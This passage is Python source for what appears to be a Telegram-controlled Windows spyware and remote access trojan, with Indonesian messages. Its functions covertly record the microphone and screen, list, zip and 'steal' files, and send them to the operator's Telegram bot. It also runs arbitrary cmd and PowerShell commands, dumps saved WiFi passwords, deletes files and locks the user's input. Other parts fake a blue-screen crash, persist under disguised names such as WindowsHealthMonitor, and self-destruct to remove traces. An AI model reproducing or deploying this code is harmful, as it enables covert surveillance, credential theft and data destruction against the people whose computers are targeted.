        kirim_pesan(f"🎤 *Menyadap suara sekitar selama {seconds} detik...*")
        try:
            rekaman = sd.rec(int(seconds * fs), samplerate=fs, channels=1)
            sd.wait()
            # FIX: Use folder_name (writable AppData) not resource_path (read-only _MEIPASS)
            path_audio = os.path.join(folder_name, "sadap.wav")
            
            # Save audio without Scipy to keep EXE size small
            with wave.open(path_audio, 'wb') as wf:
                wf.setnchannels(1)
                wf.setsampwidth(2) # 16-bit
                wf.setframerate(fs)
                # Convert data to the correct format for .wav files
                wf.writeframes((rekaman * 32767).astype(np.int16).tobytes())

            with open(path_audio, "rb") as audio:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendVoice", data={"chat_id": CHAT_ID}, files={"voice": audio})
            try: os.remove(path_audio)
            except: pass
        except Exception as e:
            kirim_pesan(f"❌ Gagal menyadap suara: {e}")
    threading.Thread(target=rekam, daemon=True).start()

# --- REMOTE FILE EXPLORER ---
def cmd_ls(path):
    try:
        # If path is empty, show available drives
        if not path:
            drives = []
            bitmask = ctypes.windll.kernel32.GetLogicalDrives()
            for letter in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ':
                if bitmask & 1:
                    drives.append(f"{letter}:\\")
                bitmask >>= 1
                
            drive_list = "\n".join([f"💽 `{d}`" for d in drives])
            return kirim_pesan(f"📂 **Daftar Drive Terdeteksi:**\n━━━━━━━━━━━━━━━\n{drive_list}\n\n_Gunakan `/ls C:\` untuk menjelajah._")

        # Path shortcuts
        if path.lower() == "desktop":
            path = os.path.join(os.environ['USERPROFILE'], 'Desktop')
        elif path.lower() == "documents":
            path = os.path.join(os.environ['USERPROFILE'], 'Documents')
        elif path.lower() == "downloads":
            path = os.path.join(os.environ['USERPROFILE'], 'Downloads')

        if not os.path.exists(path):
            return kirim_pesan(f"❌ Folder `{path}` tidak ditemukan.")

        files = os.listdir(path)
        item_list = []
        for f in files[:30]: # Limit to 30 items to avoid Telegram message length limits
            full_p = os.path.join(path, f)
            if os.path.isdir(full_p):
                item_list.append(f"📁 `{f}`")
            else:
                try: 
                    size_kb = os.path.getsize(full_p) // 1024
                    size_str = f"{size_kb} KB" if size_kb < 1024 else f"{size_kb//1024} MB"
                except: 
                    size_str = "? KB"
                item_list.append(f"📄 `{f}` ({size_str})")
                
        daftar = "\n".join(item_list)
        if not daftar: daftar = "_(Folder Kosong)_"
        
        info_tambahan = f"\n\n_(Menampilkan 30 item pertama dari {len(files)})_" if len(files) > 30 else ""
        
        kirim_pesan(f"📂 **Isi Folder:** `{path}`\n━━━━━━━━━━━━━━━\n{daftar}{info_tambahan}")
    except PermissionError:
        kirim_pesan(f"❌ Gagal akses folder (Akses Ditolak): {path}")
    except Exception as e:
        kirim_pesan(f"❌ Gagal akses folder: {e}")

def cmd_download(path):
    try:
        if os.path.exists(path):
            kirim_pesan(f"⏳ Sedang mengunduh `{os.path.basename(path)}`...")
            with open(path, "rb") as f:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": f})
        else:
            kirim_pesan("❌ File tidak ditemukan.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal ambil file: {e}")

def cmd_delete(path):
    try:
        if os.path.exists(path):
            if os.path.isdir(path):
                import shutil
                shutil.rmtree(path)
                kirim_pesan(f"🗑️ **Folder Berhasil Dihapus:**\n`{path}`")
            else:
                os.remove(path)
                kirim_pesan(f"🗑️ **File Berhasil Dihapus:**\n`{path}`")
        else:
            kirim_pesan("❌ File/Folder tidak ditemukan.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menghapus: {e}")

def cmd_zipfolder(path):
    try:
        # Path shortcuts
        if path.lower() == "desktop": path = os.path.join(os.environ['USERPROFILE'], 'Desktop')
        elif path.lower() == "documents": path = os.path.join(os.environ['USERPROFILE'], 'Documents')
        elif path.lower() == "downloads": path = os.path.join(os.environ['USERPROFILE'], 'Downloads')

        if not os.path.exists(path) or not os.path.isdir(path):
            return kirim_pesan(f"❌ Folder `{path}` tidak ditemukan atau bukan sebuah folder.")
            
        kirim_pesan(f"⏳ Sedang mengompres folder `{os.path.basename(path)}`...\nMohon tunggu (jika folder besar akan lama).")
        
        import zipfile
        zip_path = os.path.join(folder_name, f"ZIPPED_{os.path.basename(path)}.zip")
        
        # Shutil make_archive lebih mudah
        import shutil
        shutil.make_archive(zip_path.replace('.zip', ''), 'zip', path)
        
        kirim_pesan(f"✅ Folder berhasil dikompres! Mengirim file ZIP...")
        with open(zip_path, "rb") as z:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": z})
            
        os.remove(zip_path)
    except Exception as e:
        kirim_pesan(f"❌ Gagal Zip Folder: {e}")

def cmd_addfile(file_id, file_name, destination_folder):
    def download_task():
        try:
            if not os.path.exists(destination_folder):
                os.makedirs(destination_folder)
            
            # Ambil file_path dari Telegram
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            if not file_info.get("ok"):
                kirim_pesan("❌ Gagal mendapatkan info file.")
                return
                
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            kirim_pesan(f"⏳ Sedang mengunduh file `{file_name}`...")
            
            file_data = requests.get(download_url).content
            final_path = os.path.join(destination_folder, file_name)
            
            with open(final_path, 'wb') as f:
                f.write(file_data)
                
            kirim_pesan(f"✅ **File Berhasil Diunduh!**\nTersimpan di:\n`{final_path}`")
        except Exception as e:
            kirim_pesan(f"❌ Gagal mengunduh file: {e}")

    threading.Thread(target=download_task, daemon=True).start()

def cmd_playaudio_reply(file_id):
    def play_audio():
        try:
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            if not file_info.get("ok"): return kirim_pesan("❌ Gagal mendapatkan info audio.")
            
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            kirim_pesan("⏳ Mengunduh audio dari Telegram...")
            audio_data = requests.get(download_url).content
            
            # Extension handling (save as mp3/wav fallback)
            ext = os.path.splitext(file_path)[1]
            if not ext: ext = ".mp3"
            
            save_path = os.path.join(folder_name, f"temp_audio{ext}")
            with open(save_path, 'wb') as f:
                f.write(audio_data)
                
            kirim_pesan("🎵 **Memutar Audio Kustom di PC Target!**")
            
            # Gunakan mciSendString agar bisa mutar MP3 tanpa external library
            import ctypes
            # Close any leftover MCI alias
            ctypes.windll.winmm.mciSendStringW("close temp_audio", None, 0, None)
            
            # Open and play the audio
            cmd_open = f'open "{save_path}" alias temp_audio'
            ctypes.windll.winmm.mciSendStringW(cmd_open, None, 0, None)
            ctypes.windll.winmm.mciSendStringW("play temp_audio wait", None, 0, None)
            ctypes.windll.winmm.mciSendStringW("close temp_audio", None, 0, None)
            
            os.remove(save_path)
            kirim_pesan("✅ **Pemutaran Selesai.**")
        except Exception as e:
            kirim_pesan(f"❌ Gagal memutar audio kustom: {e}")
            
    threading.Thread(target=play_audio, daemon=True).start()

def cmd_sendfile_to_pc(file_id, target_path, file_name_fallback):
    def send_task():
        try:
            # Pastikan direktori tujuan ada
            if target_path.lower() == "desktop":
                dest_dir = os.path.join(os.environ['USERPROFILE'], 'Desktop')
                final_path = os.path.join(dest_dir, file_name_fallback)
            else:
                # Jika target_path adalah file lengkap
                if os.path.splitext(target_path)[1]:
                    final_path = target_path
                    dest_dir = os.path.dirname(final_path)
                else:
                    # Jika target_path hanya folder
                    dest_dir = target_path
                    final_path = os.path.join(dest_dir, file_name_fallback)
                    
            if not os.path.exists(dest_dir):
                os.makedirs(dest_dir)
                
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            if not file_info.get("ok"): return kirim_pesan("❌ Gagal mendapatkan info file.")
            
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            kirim_pesan(f"⏳ Mengunduh file dari Telegram ke:\n`{final_path}`")
            file_data = requests.get(download_url).content
            
            with open(final_path, 'wb') as f:
                f.write(file_data)
                
            kirim_pesan(f"✅ **FILE BERHASIL DIINJEKSI!**\nSelesai menyimpan file ke PC Target.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal inject file: {e}")
            
    threading.Thread(target=send_task, daemon=True).start()

# --- PREMIUM TROLL FEATURES ---
def cmd_screenrec(duration):
    def rekam():
        try:
            durasi = int(duration)
            kirim_pesan(f"🎥 Sedang merekam layar selama {durasi} detik...")
            import numpy as np
            from PIL import ImageGrab
            
            # Get screen resolution
            img = ImageGrab.grab()
            width, height = img.size
            fourcc = cv2.VideoWriter_fourcc(*'XVID')
            path_video = os.path.join(folder_name, "screen_record.avi")
            
            out = cv2.VideoWriter(path_video, fourcc, 10.0, (width, height))
            
            start_time = time.time()
            # 10 fps loop
            while time.time() - start_time < durasi:
                img = ImageGrab.grab()
                frame = cv2.cvtColor(np.array(img), cv2.COLOR_RGB2BGR)
                out.write(frame)
                time.sleep(0.1) # 10 FPS
                
            out.release()
            
            with open(path_video, "rb") as video:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": video})
            os.remove(path_video)
        except Exception as e:
            kirim_pesan(f"❌ Gagal merekam layar: {e}")
    threading.Thread(target=rekam, daemon=True).start()

def cmd_freeze(duration):
    def freeze_task():
        try:
            durasi = int(duration)
            kirim_pesan(f"🐀 Mouse & Keyboard target DIBEKUKAN selama {durasi} detik!")
            
            w, h = pyautogui.size()
            center_x, center_y = w // 2, h // 2
            start_time = time.time()
            
            # Block input using a listener and force cursor to center
            def block_input(key):
                return False
                
            with keyboard.Listener(suppress=True) as listener:
                while time.time() - start_time < durasi:
                    pyautogui.moveTo(center_x, center_y, _pause=False)
                    time.sleep(0.01)
                    if time.time() - start_time >= durasi:
                        listener.stop()
                        break
            
            kirim_pesan(f"🔓 Efek beku telah usai.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal membekukan: {e}")
    threading.Thread(target=freeze_task, daemon=True).start()

def cmd_wallpaper(file_id):
    def ganti_wp():
        try:
            # Unduh gambar
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            if not file_info.get("ok"): return kirim_pesan("❌ Gagal mendapatkan info file.")
            
            file_path = file_info['result']['file_path']
            download_url = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
            
            img_data = requests.get(download_url).content
            wp_path = os.path.join(folder_name, "troll_wallpaper.jpg")
            with open(wp_path, 'wb') as f:
                f.write(img_data)
                
            # Ganti Wallpaper Windows
            ctypes.windll.user32.SystemParametersInfoW(20, 0, os.path.abspath(wp_path), 3)
            kirim_pesan("🖼️ **Wallpaper Target Berhasil Diganti!**")
        except Exception as e:
            kirim_pesan(f"❌ Gagal mengganti wallpaper: {e}")
    threading.Thread(target=ganti_wp, daemon=True).start()

def cmd_volume(mode):
    try:
        import ctypes
        if mode.lower() == "max":
            for _ in range(50):
                ctypes.windll.user32.keybd_event(0xAF, 0, 0, 0)
                ctypes.windll.user32.keybd_event(0xAF, 0, 2, 0)
            kirim_pesan("🔊 **Volume Laptop Target DINAJAKKAN KE 100%!** (Mute dilepas)")
        elif mode.lower() == "mute":
            ctypes.windll.user32.keybd_event(0xAD, 0, 0, 0)
            ctypes.windll.user32.keybd_event(0xAD, 0, 2, 0)
            kirim_pesan("🔇 **Volume Laptop Target DIMUTE secara rahasia!**")
        else:
            kirim_pesan("❌ Format: /volume max atau /volume mute")
    except Exception as e:
        kirim_pesan(f"❌ Gagal atur volume: {e}")

def cmd_bsod():
    def show_bsod():
        bsod = tk.Tk()
        bsod.attributes("-fullscreen", True) # Fullscreen
        bsod.attributes("-topmost", True) # Paling atas
        bsod.config(bg="#0078D7", cursor="none") # Windows-style blue background, cursor hidden
        
        # Override Alt+F4 / close button to prevent dismissal
        def disable_event():
            pass
            
        bsod.protocol("WM_DELETE_WINDOW", disable_event)
        
        w_height = bsod.winfo_screenheight()
        w_width = bsod.winfo_screenwidth()
        
        frame = tk.Frame(bsod, bg="#0078D7", padx=w_width//8, pady=w_height//8)
        frame.pack(fill=tk.BOTH, expand=True)

        emoticon = tk.Label(frame, text=":(", font=("Segoe UI", 120), bg="#0078D7", fg="white")
        emoticon.pack(anchor="w")

        title = tk.Label(frame, text="\nYour PC ran into a problem and needs to restart. We're\njust collecting some error info, and then we'll restart for\nyou.", font=("Segoe UI", 24), bg="#0078D7", fg="white", justify="left")
        title.pack(anchor="w")

        percent = tk.Label(frame, text="\n0% complete", font=("Segoe UI", 24), bg="#0078D7", fg="white", justify="left")
        percent.pack(anchor="w")

        # Fake loading effect
        def update_percent(p):
            if p <= 100:
                percent.config(text=f"\n{p}% complete")
                # Random delay for realistic loading animation
                bsod.after(np.random.randint(1000, 4000), update_percent, p + np.random.randint(5, 15))
            else:
                bsod.destroy()

        bsod.after(2000, update_percent, 5)
        bsod.mainloop()
        
    threading.Thread(target=show_bsod, daemon=True).start()
    kirim_pesan("😡 **LAYAR BIRU (BSOD) PALSU TENGAH DILUNCURKAN KE TARGET!**")

def cmd_steal(ekstensi):
    def do_steal():
        try:
            if not ekstensi.startswith("."): 
                ekst_fix = "." + ekstensi
            else:
                ekst_fix = ekstensi
                
            desktop = os.path.join(os.environ['USERPROFILE'], 'Desktop')
            docs = os.path.join(os.environ['USERPROFILE'], 'Documents')
            targets = [desktop, docs]
            
            found_files = []
            
            kirim_pesan(f"🕵️ Sedang mencari semua file `{ekst_fix}` di Desktop dan Documents...")
            
            for folder in targets:
                for root, dirs, files in os.walk(folder):
                    for file in files:
                        if file.lower().endswith(ekst_fix.lower()):
                            found_files.append(os.path.join(root, file))
                            if len(found_files) > 20: # Batasi agar gak terlalu lama ZIP-nya
                                break
                    if len(found_files) > 20:
                        break
                        
            if not found_files:
                return kirim_pesan(f"⭕ Tidak ada file `{ekst_fix}` yang ditemukan.")
                
            import zipfile
            zip_path = os.path.join(folder_name, f"STOLEN_{ekstensi.replace('.', '')}.zip")
            
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for file in found_files:
                    zipf.write(file, os.path.basename(file))
            
            kirim_pesan(f"✅ Ditemukan {len(found_files)} file! Sedang mengirim ke Anda...")
            
            with open(zip_path, "rb") as z:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": z})
            
            os.remove(zip_path)
            
        except Exception as e:
            kirim_pesan(f"❌ Gagal mencuri file: {e}")
            
    threading.Thread(target=do_steal, daemon=True).start()

tk_hidden = False
def cmd_hidetaskbar():
    global tk_hidden
    try:
        hwnd = ctypes.windll.user32.FindWindowW("Shell_traywnd", None)
        if not tk_hidden:
            ctypes.windll.user32.ShowWindow(hwnd, 0) # 0 = SW_HIDE
            tk_hidden = True
            kirim_pesan("🎭 **Taskbar Windows telah DILENYAPKAN!** (Gunakan command ini lagi untuk memunculkannya)")
        else:
            ctypes.windll.user32.ShowWindow(hwnd, 5) # 5 = SW_SHOW
            tk_hidden = False
            kirim_pesan("🎭 **Taskbar Windows dimunculkan kembali.**")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menyembunyikan taskbar: {e}")

icons_hidden = False
def cmd_hideicons():
    global icons_hidden
    try:
        # Technique to hide desktop icons via Win32 API
        hwnd = ctypes.windll.user32.FindWindowW("Progman", "Program Manager")
        hwnd = ctypes.windll.user32.FindWindowExW(hwnd, 0, "SHELLDLL_DefView", None)
        hwnd = ctypes.windll.user32.FindWindowExW(hwnd, 0, "SysListView32", "FolderView")
        
        if hwnd:
            if not icons_hidden:
                ctypes.windll.user32.ShowWindow(hwnd, 0) # HIDE
                icons_hidden = True
                kirim_pesan("🪄 **Semua Ikon Desktop telah Dihilangkan seperti sulap!** (Ketik lagi untuk memunculkan)")
            else:
                ctypes.windll.user32.ShowWindow(hwnd, 5) # SHOW
                icons_hidden = False
                kirim_pesan("🪄 **Ikon Desktop dimunculkan kembali.**")
        else:
            kirim_pesan("❌ Gagal menemukan Window Desktop (Handle = 0)")
    except Exception as e:
        kirim_pesan(f"❌ Gagal memanipulasi desktop ikon: {e}")

# --- ULTIMATE TROLL FEATURES ---

def cmd_monitoff():
    try:
        # Send WM_SYSCOMMAND with SC_MONITORPOWER = 2 (DISPLAY OFF)
        ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
        kirim_pesan("🖥️ **Blackout Layar Dieksekusi!**\nLayar target mati total secara fisik.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mematikan layar: {e}")

def cmd_crazymouse(duration):
    def crazy_routine():
        try:
            durasi = int(duration)
            kirim_pesan(f"🖱️ Mouse target mulai 'Kerasukan' selama {durasi} detik!")
            start_time = time.time()
            w, h = pyautogui.size()
            
            while time.time() - start_time < durasi:
                # Move mouse to a random position on screen
                rx, ry = np.random.randint(0, w), np.random.randint(0, h)
                try:
                    pyautogui.moveTo(rx, ry, duration=0.2, _pause=False)
                except pyautogui.FailSafeException:
                    pass
                time.sleep(0.1)
                
            kirim_pesan("🖱️ Efek kerasukan mouse telah usai.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal mengeksekusi crazymouse: {e}")
            
    threading.Thread(target=crazy_routine, daemon=True).start()

def cmd_eject():
    try:
        # Menggunakan mciSendStringW dari winmm.dll
        ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None)
        kirim_pesan("💿 **CD/DVD ROM Berhasil Dikeluarkan (Eject) secara Ghaib!**")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mengeluarkan CD/DVD ROM: {e}")

def cmd_spamkey(huruf, jumlah):
    def spamming():
        try:
            total = int(jumlah)
            kirim_pesan(f"⌨️ Men-spam tombol `{huruf}` sebanyak {total} kali...")
            
            for _ in range(total):
                pyautogui.press(huruf, _pause=False)
                time.sleep(0.05) # Jedaa super singkat
                
            kirim_pesan("⌨️ Spam keyboard selesai.")
        except Exception as e:
            kirim_pesan(f"❌ Gagal spamming: {e}")
            
    threading.Thread(target=spamming, daemon=True).start()

def cmd_fakeupdate():
    try:
        # Open the prank Windows Update website in fullscreen using the default browser
        # Using fakeupdate.net for the prank
        url = "https://fakeupdate.net/win11/"
        webbrowser.open(url)
        kirim_pesan("🌐 **Fake Windows Update telah diinject!**\nTarget akan kepanikan mengira sedang ada update besar. *(Tips: Gabungkan dengan /freeze agar mereka tidak bisa keluar)*")
    except Exception as e:
        kirim_pesan(f"❌ Gagal buka fake update: {e}")

def cmd_playbeep():
    def beep_routine():
        kirim_pesan("🔊 Menyalakan dering bising MB (MotherBoard) selama beberapa detik...")
        try:
            for _ in range(15):
                freq = np.random.randint(1000, 3000) # Frekuensi mengganggu
                winsound.Beep(freq, 400)
                time.sleep(np.random.uniform(0.1, 0.5))
        except Exception as e:
             kirim_pesan(f"❌ Gagal menyalakan beep: {e}")
             
    threading.Thread(target=beep_routine, daemon=True).start()

# --- FITUR REMOTE SHELL (CMD) ---
def cmd_shell(command):
    try:
        # Menjalankan perintah secara background melalui subprocess
        # stderr=subprocess.STDOUT memastikan pesan error juga tertangkap
        output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL)
        result = output.decode('cp437', errors="replace") # Menggunakan cp437 agar karakter khusus CMD tidak pecah
        
        if not result.strip():
            result = "✅ Perintah berhasil dijalankan (Tidak ada output)."
            
        # Potong jika lebih dari limit Telegram (4096)
        if len(result) > 4000:
            result = result[:4000] + "\n\n... (Output terlalu panjang, dipotong) ..."
            
        kirim_pesan(f"💻 **Terminal Output:**\n`{result}`")
    except subprocess.CalledProcessError as e:
        error_out = e.output.decode('cp437', errors="replace")
        kirim_pesan(f"⚠️ **Error (Code {e.returncode}):**\n`{error_out}`")
    except Exception as e:
        kirim_pesan(f"❌ **Fatal Error:** `{e}`")

# --- RENAME & FULL SYSTEM SPEC ---
def cmd_rename(new_name):
    global MY_HOSTNAME, IS_ACTIVATED, is_targeted
    try:
        new_name_clean = new_name.strip().upper()
        if not new_name_clean:
            return kirim_pesan("❌ Nama tidak boleh kosong!")
            
        with open(custom_name_file, "w") as f:
            f.write(new_name_clean)
            
        lama = MY_HOSTNAME
        MY_HOSTNAME = new_name_clean
        
        if not IS_ACTIVATED:
            IS_ACTIVATED = True
            is_targeted = True  # Otomatis in-focus setelah registrasi
            kirim_pesan(f"✅ **AKTIVASI BERHASIL!**\nBot sekarang resmi bernama: `[{MY_HOSTNAME}]`.\nSemua fitur sekarang telah aktif! 🚀")
            cmd_start(targeted=True)
        else:
            kirim_pesan(f"✅ **ID Bot Berhasil Diganti!**\nLama: `{lama}`\nBaru: `{MY_HOSTNAME}`")
    except Exception as e:
        kirim_pesan(f"❌ Gagal menyimpan nama kustom: {e}")

def cmd_fullspec():
    try:
        import platform
        path_spec = os.path.join(folder_name, "System_Spec.txt")
        
        # Get GPU info via PowerShell (WMIC is deprecated in Windows 11)
        try:
            gpu_info = subprocess.check_output('powershell "Get-CimInstance Win32_VideoController | Select-Object -ExpandProperty Name"', shell=True).decode('cp437').strip().split('\n')[0].strip()
        except:
            gpu_info = "Unknown GPU"
        
        spec_data = (
            f"=== SPY BOT HARDWARE REPORT ===\n"
            f"ID BOT      : {MY_HOSTNAME}\n"
            f"TANGGAL     : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
            f"--------------------------------\n"
            f"OPERATING SYSTEM : {platform.system()} {platform.release()} ({platform.version()})\n"
            f"HOSTNAME         : {socket.gethostname()}\n"
            f"PROCESSOR        : {platform.processor()}\n"
            f"CPU CORES        : {psutil.cpu_count(logical=False)} Physical, {psutil.cpu_count(logical=True)} Logical\n"
            f"RAM TOTAL        : {round(psutil.virtual_memory().total / (1024**3), 2)} GB\n"
            f"GPU              : {gpu_info}\n"
            f"DISK TOTAL       : {round(psutil.disk_usage('/').total / (1024**3), 2)} GB\n"
            f"BATERAI          : {psutil.sensors_battery().percent if psutil.sensors_battery() else 'N/A'}%\n"
            f"--------------------------------\n"
        )
        
        with open(path_spec, "w") as f:
            f.write(spec_data)
        
        with open(path_spec, "rb") as f:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID, "caption": "📑 Laporan Spesifikasi Lengkap"}, files={"document": f})
        
        os.remove(path_spec)
    except Exception as e:
        kirim_pesan(f"❌ Gagal membuat laporan spek: {e}")

# --- GHOST MODE (STEALTH HIDE) ---
# (stealth_install was moved to the top for earlier execution)

def cmd_unhideapp():
    try:
        desktop = os.path.join(os.path.join(os.environ['USERPROFILE']), 'Desktop')
        target_path = os.path.join(desktop, "SPY_BOT_RESTORED.exe")
        current_exe = sys.executable
        
        import shutil
        shutil.copy2(current_exe, target_path)
        
        # Hapus dari Startup
        import winreg
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
                winreg.DeleteValue(key, "WindowsHealthMonitor")
        except: pass
        
        kirim_pesan("✅ **Bot Muncul Kembali!**\nFile telah dipindah ke Desktop sebagai `SPY_BOT_RESTORED.exe`. Bot akan berhenti sekarang.")
        time.sleep(2)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ Gagal unhide: {e}")

def cmd_cleanbot():
    try:
        kirim_pesan("⚠️ **MENGHAPUS BOT SECARA PERMANEN...**\nSeluruh jejak akan dihapus dalam 5 detik. Selamat tinggal Bos! 🫡")
        time.sleep(3)
        
        # 1. Remove Registry startup entries
        import winreg
        try:
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
                winreg.DeleteValue(key, "WindowsHealthMonitor")
                winreg.DeleteValue(key, "WindowsMediaService")
        except: pass

        # 2. Remove Task Scheduler entries
        try:
            subprocess.run(["schtasks", "/delete", "/tn", "WindowsSystemUpdater", "/f"], creationflags=subprocess.CREATE_NO_WINDOW)
        except: pass
        
        current_exe = sys.executable
        hide_path1 = os.path.join(os.environ['APPDATA'], "WindowsHealth", "WinHelper.exe")
        hide_path2 = os.path.join(os.environ['LOCALAPPDATA'], "ServiceData", "ServiceTask.exe")
        
        # 3. CMD command to delete all related files and exit
        folder1 = os.path.dirname(hide_path1)
        folder2 = os.path.dirname(hide_path2)
        folder_logs = folder_name # folder SystemLogs/MediaCapture
        
        # Delete bot files, log folders, and hidden directories
        cmd = f'timeout /t 3 > nul & del /f /q "{current_exe}" & del /f /q "{hide_path1}" & del /f /q "{hide_path2}" & rd /s /q "{folder1}" & rd /s /q "{folder2}" & rd /s /q "{os.path.dirname(folder_logs)}"'
        subprocess.Popen(cmd, shell=True, env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW)
        os._exit(0)
    except Exception as e:
        kirim_pesan(f"❌ Gagal Self-Destruct: {e}")
        
def cmd_botoff():
    kirim_pesan("🔌 **Mematikan Program Bot...**\nSistem monitoring akan berhenti sekarang.")
    # Brief delay to allow final messages to send
    time.sleep(2)
    # os._exit(0) terminates instantly
    # or use sys.exit() to trigger atexit handlers normally
    os._exit(0)

# --- FITUR POPUP (TEROR PESAN - VERSI TOPMOST) ---
def cmd_popup(teks):
    def show_msg():
        # MB_OK (0x0) | MB_ICONWARNING (0x30) | MB_TOPMOST (0x40000) | MB_SETFOREGROUND (0x10000)
        # MB_SYSTEMMODAL (0x1000) forces the popup to always appear on top
        ctypes.windll.user32.MessageBoxW(
            0, 
            teks, 
            "SYSTEM WARNING", 
            0x0 | 0x30 | 0x40000 | 0x10000 | 0x1000
        )
    
    threading.Thread(target=show_msg, daemon=True).start()
    kirim_pesan(f"📩 Pesan popup terkirim & dipaksa muncul di depan: _{teks}_")

def pesan_perpisahan():
    try:
        waktu_off = datetime.now().strftime('%H:%M:%S')
        # Kirim pesan terakhir ke Telegram
        requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                      data={"chat_id": CHAT_ID, 
                            "text": f"👋 **SISTEM OFFLINE / SHUTDOWN**\n━━━━━━━━━━━━━━━\n⏰ Jam: {waktu_off}\n🔌 Bot telah berhenti berjalan.\n\nSampai jumpa lagi, Bos! 🫡"})
    except:
        pass

# Register this function with atexit to send a farewell message on any exit
atexit.register(pesan_perpisahan)

# --- CAPTURE WINDOWS SHUTDOWN EVENT ---
def on_shutdown_event(sig):
    if sig == 5: # CTRL_SHUTDOWN_EVENT
        pesan_perpisahan()
        time.sleep(2) # Give time to send the message before the OS kills the thread
    return True

try:
    import win32api
    win32api.SetConsoleCtrlHandler(on_shutdown_event, True)
except: pass

# --- PROCESS MONITOR (running applications) ---
def cmd_process():
    processes = []
    # Get the top 10 processes by CPU usage
    for proc in sorted(psutil.process_iter(['name', 'cpu_percent']), key=lambda p: p.info['cpu_percent'], reverse=True)[:10]:
        processes.append(f"🔹 {proc.info['name']} ({proc.info['cpu_percent']}%)")
    
    daftar = "\n".join(processes)
    kirim_pesan(f"🖥️ **Top 10 Active Processes:**\n━━━━━━━━━━━━━━━\n{daftar}")

# --- WIFI SCANNER & PASSWORD RECOVERY ---
def cmd_wifi():
    try:
        # 1. Scan nearby WiFi networks
        scan_data = subprocess.check_output(['netsh', 'wlan', 'show', 'networks']).decode('cp437', errors="replace")
        ssids = [line.split(":")[1].strip() for line in scan_data.split('\n') if "SSID" in line and ":" in line]
        scan_res = "\n".join([f"📡 `{s}`" for s in ssids[:10]]) if ssids else "❌ Tidak ada WiFi terdeteksi."

        # 2. Retrieve saved WiFi passwords
        kirim_pesan(f"📡 **Daftar WiFi Sekitar:**\n{scan_res}\n\n🕵️ **Mencoba mengambil password tersimpan...**")
        
        profiles_data = subprocess.check_output(['netsh', 'wlan', 'show', 'profiles']).decode('cp437', errors="replace")
        profiles = [line.split(":")[1].strip() for line in profiles_data.split('\n') if "All User Profile" in line and ":" in line]
        
        pass_res = ""
        for i in profiles:
            try:
                detail = subprocess.check_output(['netsh', 'wlan', 'show', 'profile', i, 'key=clear']).decode('cp437', errors="replace")
                pw = [line.split(":")[1].strip() for line in detail.split('\n') if "Key Content" in line and ":" in line]
                if pw:
                    pass_res += f"📶 `{i}` : `{pw[0]}`\n"
                else:
                    pass_res += f"📶 `{i}` : `[Tanpa Password]`\n"
            except:
                pass_res += f"📶 `{i}` : `[Error]`\n"
        
        if not pass_res: pass_res = "❌ Tidak ada password tersimpan."
        
        kirim_pesan(f"🔑 **WiFi Password Recovery:**\n━━━━━━━━━━━━━━━\n{pass_res}")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mengakses adapter WiFi: {e}")

def cmd_ps(command):
    try:
        # Execute a PowerShell-specific command
        ps_cmd = f'powershell -ExecutionPolicy Bypass -Command "{command}"'
        output = subprocess.check_output(ps_cmd, shell=True, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL)
        result = output.decode('cp437', errors="replace")
        
        if not result.strip():
            result = "✅ PowerShell berhasil dijalankan (Tanpa output)."
            
        if len(result) > 4000:
            result = result[:4000] + "\n\n... (Dipotong) ..."
            
        kirim_pesan(f"🟦 **PowerShell Output:**\n`{result}`")
    except subprocess.CalledProcessError as e:
        error_out = e.output.decode('cp437', errors="replace")
        kirim_pesan(f"⚠️ **PS Error (Code {e.returncode}):**\n`{error_out}`")
    except Exception as e:
        kirim_pesan(f"❌ **PS Fatal Error:** `{e}`")

def cmd_popimg(file_id, caption_text):
    def show_window():
        try:
            # 1. Download gambar dari Telegram
            file_info = requests.get(f"https://api.telegram.org/bot{TOKEN}/getFile?file_id={file_id}").json()
            file_path = file_info['result']['file_path']
